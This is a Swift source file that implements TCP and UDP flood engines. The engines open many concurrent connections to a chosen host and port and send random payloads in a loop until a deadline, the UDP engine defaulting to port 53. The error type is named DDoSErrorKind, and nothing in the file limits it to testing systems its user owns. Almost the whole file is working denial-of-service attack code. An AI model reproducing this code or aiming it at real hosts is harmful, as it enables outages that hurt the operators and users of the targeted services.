// Sources/Proxy/FloodModes.swift
import Foundation
import Network

// MARK: - TCP Flood Engine

final class TCPFloodEngine {
    private let lock = NSLock()
    private var connections: [UUID: NWConnection] = [:]
    private let queue = DispatchQueue(label: "tcpflood.queue", attributes: .concurrent)
    private var active = false
    private var deadline = Date()
    private var host = ""
    private var port: UInt16 = 80
    private var payloadSize = 64
    private var logRing: LogRing?
    private var latency: LatencyWindow?
    private var onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?

    var activeCount: Int { lock.lock(); let c = connections.count; lock.unlock(); return c }

    func start(host: String, port: UInt16, concurrency: Int,
               payloadSize: Int, deadline: Date,
               limiter: ConcurrencyLimiter?,
               logRing: LogRing?, latency: LatencyWindow?,
               onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?) {
        self.host = host
        self.port = port
        self.payloadSize = Swift.max(1, payloadSize)
        self.deadline = deadline
        self.logRing = logRing
        self.latency = latency
        self.onRecord = onRecord
        active = true

        let perWorker = Swift.max(1, concurrency)
        for _ in 0..<perWorker {
            if !active { break }
            openOne()
        }
    }

    func stop() {
        active = false
        lock.lock()
        let all = Array(connections.values)
        connections.removeAll()
        lock.unlock()
        all.forEach { $0.cancel() }
    }

    private func makeParams() -> NWParameters {
        let tcp = NWProtocolTCP.Options()
        tcp.noDelay = true
        tcp.connectionTimeout = 15
        return NWParameters(tls: nil, tcp: tcp)
    }

    private func openOne() {
        guard active, Date() < deadline else { return }
        guard let p = NWEndpoint.Port(rawValue: port) else { return }
        let conn = NWConnection(host: NWEndpoint.Host(host), port: p, using: makeParams())
        let id = UUID()
        lock.lock(); connections[id] = conn; lock.unlock()
        let t0 = Date()

        conn.stateUpdateHandler = { [weak self] state in
            guard let self, self.active else { return }
            switch state {
            case .ready:
                let payload = Data((0..<self.payloadSize).map { _ in UInt8.random(in: 0...255) })
                conn.send(content: payload, completion: .contentProcessed { [weak self] err in
                    guard let self else { return }
                    let ms = Int(Date().timeIntervalSince(t0) * 1000)
                    let ok = err == nil
                    let errKind: DDoSErrorKind? = ok ? nil : .other
                    self.latency?.add(ms)
                    self.onRecord?(ok, payload.count, ms, errKind)
                    conn.cancel()
                    self.cleanup(id: id)
                    if self.active, Date() < self.deadline { self.openOne() }
                })
            case .failed, .cancelled:
                let ms = Int(Date().timeIntervalSince(t0) * 1000)
                self.latency?.add(ms)
                self.onRecord?(false, 0, ms, .refused)
                self.cleanup(id: id)
                if self.active, Date() < self.deadline { self.openOne() }
            default: break
            }
        }
        conn.start(queue: queue)
    }

    private func cleanup(id: UUID) {
        lock.lock(); connections.removeValue(forKey: id); lock.unlock()
    }
}

// MARK: - UDP Flood Engine

final class UDPFloodEngine {
    private let lock = NSLock()
    private var connections: [UUID: NWConnection] = [:]
    private let queue = DispatchQueue(label: "udpflood.queue", attributes: .concurrent)
    private var active = false
    private var deadline = Date()
    private var host = ""
    private var port: UInt16 = 53
    private var payloadSize = 512
    private var pps: Double = 0
    private var logRing: LogRing?
    private var latency: LatencyWindow?
    private var onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?

    var activeCount: Int { lock.lock(); let c = connections.count; lock.unlock(); return c }

    func start(host: String, port: UInt16, concurrency: Int,
               payloadSize: Int, pps: Double, deadline: Date,
               logRing: LogRing?, latency: LatencyWindow?,
               onRecord: ((Bool, Int, Int, DDoSErrorKind?) -> Void)?) {
        self.host = host
        self.port = port
        self.payloadSize = Swift.max(1, payloadSize)
        self.pps = pps
        self.deadline = deadline
        self.logRing = logRing
        self.latency = latency
        self.onRecord = onRecord
        active = true

        for _ in 0..<Swift.max(1, concurrency) {
            if !active { break }
            openOne()
        }
    }

    func stop() {
        active = false
        lock.lock()
        let all = Array(connections.values)
        connections.removeAll()
        lock.unlock()
        all.forEach { $0.cancel() }
    }

    private func makeParams() -> NWParameters {
        let udp = NWProtocolUDP.Options()
        return NWParameters(udp: udp)
    }

    private func openOne() {
        guard active, Date() < deadline else { return }
        guard let p = NWEndpoint.Port(rawValue: port) else { return }
        let conn = NWConnection(host: NWEndpoint.Host(host), port: p, using: makeParams())
        let id = UUID()
        lock.lock(); connections[id] = conn; lock.unlock()

        conn.stateUpdateHandler = { [weak self] state in
            guard let self, self.active else { return }
            switch state {
            case .ready:
                self.burst(conn: conn, id: id)
            case .failed, .cancelled:
                self.cleanup(id: id)
                if self.active, Date() < self.deadline { self.openOne() }
            default: break
            }
        }
        conn.start(queue: queue)
    }

    private func burst(conn: NWConnection, id: UUID) {
        guard active, Date() < deadline else {
            conn.cancel(); cleanup(id: id); return
        }
        let payload = Data((0..<payloadSize).map { _ in UInt8.random(in: 0...255) })
        let t0 = Date()
        conn.send(content: payload, completion: .contentProcessed { [weak self] err in
            guard let self else { return }
            let ms = Int(Date().timeIntervalSince(t0) * 1000)
            let ok = err == nil
            self.latency?.add(ms)
            self.onRecord?(ok, payload.count, ms, ok ? nil : .other)
            // Rate-limit per-connection burst if pps is set.
            let delay: TimeInterval
            if self.pps > 0 {
                delay = 1.0 / Swift.max(1.0, self.pps / Double(Swift.max(1, self.activeCount)))
            } else {
                delay = 0
            }
            let work = { self.burst(conn: conn, id: id) }
            if delay > 0 {
                DispatchQueue.global().asyncAfter(deadline: .now() + delay, execute: work)
            } else {
                work()
            }
        })
    }

    private func cleanup(id: UUID) {
        lock.lock(); connections.removeValue(forKey: id); lock.unlock()
    }
}
